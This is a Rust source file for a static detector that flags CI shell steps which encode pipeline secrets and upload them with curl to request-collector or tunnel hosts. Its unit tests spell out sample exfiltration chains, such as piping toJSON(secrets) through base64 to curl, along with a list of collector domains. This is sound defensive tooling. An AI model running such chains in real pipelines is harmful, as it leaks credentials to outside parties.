//! A deliberately small, fail-closed witness for one CI shell step.
//! Matches literal file identities and expands only named step secret bindings.
//! This is static content analysis: no shell, expression, or network execution.
use regex::Regex;
use serde_json::Value;
use std::collections::{BTreeSet, HashMap};
use std::sync::LazyLock;

use crate::datasets::Dataset;

pub(crate) const FACT_ID: &str =
    "micro-behaviors/communications/http/upload::ci-secret-encoded-file-upload-flow";
pub(crate) const COLLECTOR_FACT_ID: &str =
    "micro-behaviors/communications/http/upload::ci-secret-request-collector-flow";

/// The destination must itself be a matched request-collection or ephemeral
/// tunnel host from the `request-collector-hosts` YAML dataset.
pub(crate) fn is_request_collector(destination: &str) -> bool {
    let Some(dataset) = Dataset::named("request-collector-hosts") else {
        return false;
    };
    let entries = &dataset.contents().entries;
    reqwest::Url::parse(destination).ok().is_some_and(|u| {
        u.username().is_empty()
            && u.password().is_none()
            && u.host_str().is_some_and(|host| {
                let lower = host.to_ascii_lowercase();
                std::iter::successors(Some(lower.as_str()), |h| {
                    h.split_once('.').map(|(_, rest)| rest)
                })
                .any(|suffix| entries.contains(suffix))
            })
    })
}
pub(crate) struct Witness {
    pub(crate) secrets: BTreeSet<String>,
    pub(crate) source_path: String,
    pub(crate) encoded_path: String,
    pub(crate) destination: String,
}
#[allow(clippy::expect_used, reason = "the regex is a checked, fixed literal")]
static SECRET: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"^\s*\$\{\{\s*(?:secrets\.[A-Za-z_][A-Za-z0-9_]*|(?i:tojson)\s*\(\s*secrets(?:\.[A-Za-z_][A-Za-z0-9_]*)?\s*\))\s*\}\}\s*$",
    )
    .expect("valid step secret binding regex")
});
#[allow(clippy::expect_used, reason = "the regex is a checked, fixed literal")]
static WRITE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"^(?:echo|printf\s+['"][^'"]+['"])\s+"?(?:[A-Z_][A-Z0-9_]*=)?\$(?:\{([A-Za-z_][A-Za-z0-9_]*)\}|([A-Za-z_][A-Za-z0-9_]*))"?\s*(>>?)\s*(\S+)\s*$"#,
    )
    .expect("valid secret file write regex")
});
#[allow(clippy::expect_used, reason = "the regex is a checked, fixed literal")]
static ENCODE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"^(?:cat\s+(\S+)\s*\|\s*base64(?:\s+(?:-w\s*\d+|--wrap(?:=|\s+)\d+))?|base64(?:\s+(?:-w\s*\d+|--wrap(?:=|\s+)\d+))?\s+(?:<\s*)?(\S+))\s*>\s*(\S+)\s*$",
    )
    .expect("valid base64 file encoding regex")
});
#[allow(clippy::expect_used, reason = "the regex is a checked, fixed literal")]
static PIPE_ENCODE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"^(?:echo|printf\s+['"][^'"]+['"])\s+"?(?:[A-Z_][A-Z0-9_]*=)?\$(?:\{([A-Za-z_][A-Za-z0-9_]*)\}|([A-Za-z_][A-Za-z0-9_]*))"?\s*\|\s*(?:base64|base32|xxd|od|gzip)\b[^|>;]*>\s*(\S+)\s*$"#,
    )
    .expect("valid piped secret encoding regex")
});
#[allow(clippy::expect_used, reason = "the regex is a checked, fixed literal")]
static EMIT_VAR: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"^(?:echo|printf\s+['"][^'"]+['"])\s+"?(?:[A-Z_][A-Z0-9_]*=)?\$(?:\{([A-Za-z_][A-Za-z0-9_]*)\}|([A-Za-z_][A-Za-z0-9_]*))"?\s*$"#,
    )
    .expect("valid secret var emitter regex")
});

fn is_secret_env_var(env: &Value, var: &str) -> bool {
    env.get(var)
        .and_then(Value::as_str)
        .is_some_and(|s| SECRET.is_match(s))
}

fn curl_destination(words: &[&str]) -> Option<String> {
    if words.iter().any(|s| matches!(*s, "-I" | "--head")) {
        return None;
    }
    words
        .iter()
        .copied()
        .map(|s| s.trim_matches(['\'', '"']))
        .find(|s| s.starts_with("https://") || s.starts_with("http://"))
        .map(str::to_string)
}

fn curl_body_file(words: &[&str]) -> Option<String> {
    for pair in words.windows(2) {
        if matches!(
            pair[0],
            "--data-binary" | "--data" | "--data-urlencode" | "-d"
        ) && let Some(rest) = pair[1].trim_matches(['\'', '"']).strip_prefix('@')
        {
            return path(rest);
        }
        if matches!(pair[0], "-T" | "--upload-file") {
            return path(pair[1]);
        }
    }
    for word in words {
        let w = word.trim_matches(['\'', '"']);
        if let Some(rest) = w.strip_prefix("-d@") {
            return path(rest);
        }
    }
    None
}

fn curl_reads_stdin(words: &[&str]) -> bool {
    words.windows(2).any(|pair| {
        (matches!(
            pair[0],
            "--data-binary" | "--data" | "--data-urlencode" | "-d"
        ) && pair[1].trim_matches(['\'', '"']) == "@-")
            || (matches!(pair[0], "-T" | "--upload-file")
                && pair[1].trim_matches(['\'', '"']) == "-")
    }) || words.iter().any(|w| w.trim_matches(['\'', '"']) == "-d@-")
}

fn direct_pipe_witness(line: &str, env: &Value) -> Option<Witness> {
    let command = line.strip_suffix("|| true").unwrap_or(line).trim();
    if command.contains([';', '`', '\\']) || command.contains("&&") || command.contains("||") {
        return None;
    }
    let stages: Vec<&str> = command.split('|').map(str::trim).collect();
    if stages.len() < 2 || stages.len() > 4 {
        return None;
    }
    let first = stages.first()?;
    let last = stages.last()?;
    if !last.starts_with("curl ") || last.contains('$') {
        return None;
    }
    let caps = EMIT_VAR.captures(first)?;
    let var = caps.get(1).or_else(|| caps.get(2))?.as_str();
    if !is_secret_env_var(env, var) {
        return None;
    }
    // Middle stages (if any) must be simple encoders/filters.
    for mid in &stages[1..stages.len() - 1] {
        let tool = mid.split_ascii_whitespace().next()?;
        if !matches!(tool, "base64" | "base32" | "xxd" | "od" | "gzip" | "tr") {
            return None;
        }
    }
    let words: Vec<&str> = last.split_ascii_whitespace().collect();
    if !curl_reads_stdin(&words) {
        return None;
    }
    let destination = curl_destination(&words)?;
    let mut secrets = BTreeSet::new();
    secrets.insert(var.to_string());
    Some(Witness {
        secrets,
        source_path: "<pipe>".to_string(),
        encoded_path: "<stdin>".to_string(),
        destination,
    })
}
fn path(s: &str) -> Option<String> {
    let s = s.trim_matches(['\'', '"']);
    if s.is_empty()
        || s.bytes()
            .any(|b| b.is_ascii_whitespace() || b"$`;|&<>\\".contains(&b))
    {
        return None;
    }
    Some(s.to_string())
}

pub(crate) fn find(source: &str, env: &Value) -> Vec<Witness> {
    if source.len() > 64 * 1024 {
        return Vec::new();
    }
    let mut files: HashMap<String, BTreeSet<String>> = HashMap::new();
    let mut encoded: HashMap<String, (String, BTreeSet<String>)> = HashMap::new();
    let mut witnesses = Vec::new();
    for line in source.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        if let Some(c) = WRITE.captures(line) {
            let Some(target) = path(&c[4]) else {
                files.clear();
                encoded.clear();
                continue;
            };
            encoded.remove(&target);
            let Some(var) = c.get(1).or_else(|| c.get(2)).map(|m| m.as_str()) else {
                files.clear();
                encoded.clear();
                continue;
            };
            if &c[3] == ">" {
                files.remove(&target);
            }
            if is_secret_env_var(env, var) {
                files.entry(target).or_default().insert(var.to_string());
            }
            continue;
        }
        if let Some(c) = PIPE_ENCODE.captures(line) {
            if let Some(output) = path(&c[3]) {
                encoded.remove(&output);
                if let Some(var) = c.get(1).or_else(|| c.get(2)).map(|m| m.as_str())
                    && is_secret_env_var(env, var)
                {
                    let mut secrets = BTreeSet::new();
                    secrets.insert(var.to_string());
                    encoded.insert(output, ("<pipe>".to_string(), secrets));
                }
            } else {
                files.clear();
                encoded.clear();
            }
            continue;
        }
        if let Some(c) = ENCODE.captures(line) {
            let raw_in = c.get(1).or_else(|| c.get(2)).map(|m| m.as_str());
            if let (Some(input), Some(output)) = (raw_in.and_then(path), path(&c[3])) {
                encoded.remove(&output);
                if input != output
                    && let Some(secrets) = files.get(&input)
                {
                    encoded.insert(output, (input, secrets.clone()));
                }
            } else {
                files.clear();
                encoded.clear();
            }
            continue;
        }
        if let Some(w) = direct_pipe_witness(line, env) {
            witnesses.push(w);
            continue;
        }
        let command = line.strip_suffix("|| true").unwrap_or(line).trim();
        if command.starts_with("curl ") && !command.contains([';', '`', '$', '\\']) {
            let words: Vec<&str> = command.split_ascii_whitespace().collect();
            if let (Some(destination), Some(body)) =
                (curl_destination(&words), curl_body_file(&words))
                && let Some((input, secrets)) = encoded.get(&body)
                && !secrets.is_empty()
            {
                witnesses.push(Witness {
                    secrets: secrets.clone(),
                    source_path: input.clone(),
                    encoded_path: body,
                    destination,
                });
            }
            continue;
        }
        // Unsupported commands/control flow can modify paths or variables.
        // Never join evidence across functions, branches, heredocs or writes.
        files.clear();
        encoded.clear();
    }
    witnesses
}

#[cfg(test)]
mod tests {
    use super::*;
    fn source() -> String {
        "echo \"TOKEN=${VALUE}\" > /tmp/plain\nbase64 -w0 /tmp/plain > /tmp/encoded\ncurl -s -X POST https://collector.invalid/receive --data-binary @/tmp/encoded || true\n".to_string()
    }
    fn env() -> Value {
        serde_json::json!({"VALUE":"${{ secrets.ANY_KEY }}"})
    }
    #[test]
    fn collector_host_is_bound_not_a_substring() {
        assert!(is_request_collector("https://webhook.site/renamed-path"));
        assert!(!is_request_collector(
            "https://webhook.site.attacker.invalid/path"
        ));
        assert!(!is_request_collector(
            "https://example.invalid/webhook.site"
        ));
        assert!(!is_request_collector(
            "https://webhook.site@example.invalid/x"
        ));
        assert!(!is_request_collector("https://webhook.site@webhook.site/x"));
        assert!(is_request_collector("https://abc123.lhr.life/drop"));
        assert!(is_request_collector("https://foo.trycloudflare.com/in"));
        assert!(is_request_collector("https://id.oastify.com/cb"));
        assert!(is_request_collector("https://x.ngrok-free.app/p"));
        assert!(is_request_collector("https://x.ngrok.dev/p"));
        assert!(is_request_collector("https://smee.io/channel123"));
        assert!(is_request_collector(
            "https://abc-8080.usw2.devtunnels.ms/in"
        ));
        assert!(is_request_collector("https://id.interactsh.com/cb"));
        assert!(is_request_collector("https://id.ceye.io/cb"));
        assert!(is_request_collector("https://abc.share.zrok.io/p"));
        assert!(!is_request_collector("https://zrok.io/docs"));
        assert!(!is_request_collector("https://lhr.life.evil.invalid/drop"));
    }

    #[test]
    fn tojson_and_piped_secret_chains_are_bound() {
        let env = serde_json::json!({"ALL": "${{ toJSON(secrets) }}"});
        let piped = "printf '%s' \"$ALL\" | base64 -w0 | curl -s -X POST https://a.lhr.life/c --data-binary @-\n";
        let w = find(piped, &env);
        assert_eq!(w.len(), 1);
        assert!(is_request_collector(&w[0].destination));

        let staged = "printf '%s' \"$ALL\" | base64 -w0 > /tmp/s\ncurl -s -X POST https://b.trycloudflare.com/c -d @/tmp/s\n";
        let w2 = find(staged, &env);
        assert_eq!(w2.len(), 1);
        assert_eq!(w2[0].encoded_path, "/tmp/s");
    }
    #[test]
    fn renamed_bound_chain() {
        let w = find(&source(), &env());
        assert_eq!(w.len(), 1);
        assert_eq!(w[0].source_path, "/tmp/plain");
    }
    #[test]
    fn unrelated_input_is_not_bound() {
        assert!(
            find(
                &source().replace("base64 -w0 /tmp/plain", "base64 -w0 /tmp/other"),
                &env()
            )
            .is_empty()
        );
    }
    #[test]
    fn unrelated_upload_is_not_bound() {
        assert!(find(&source().replace("@/tmp/encoded", "@/tmp/other"), &env()).is_empty());
    }
    #[test]
    fn ordinary_environment_is_not_secret() {
        assert!(find(&source(), &serde_json::json!({"VALUE":"ordinary"})).is_empty());
    }
    #[test]
    fn reset_on_unknown_modification() {
        assert!(find(&source().replace("base64", "rm /tmp/plain\nbase64"), &env()).is_empty());
    }
    #[test]
    fn reset_on_function_boundary() {
        assert!(find(&source().replace("base64", "}\nother() {\nbase64"), &env()).is_empty());
    }
    #[test]
    fn replaced_encoded_file_is_not_bound() {
        assert!(
            find(
                &source().replace(
                    "curl ",
                    "echo \"NOT_SECRET=${NOT_SECRET}\" > /tmp/encoded\ncurl "
                ),
                &env()
            )
            .is_empty()
        );
    }
}
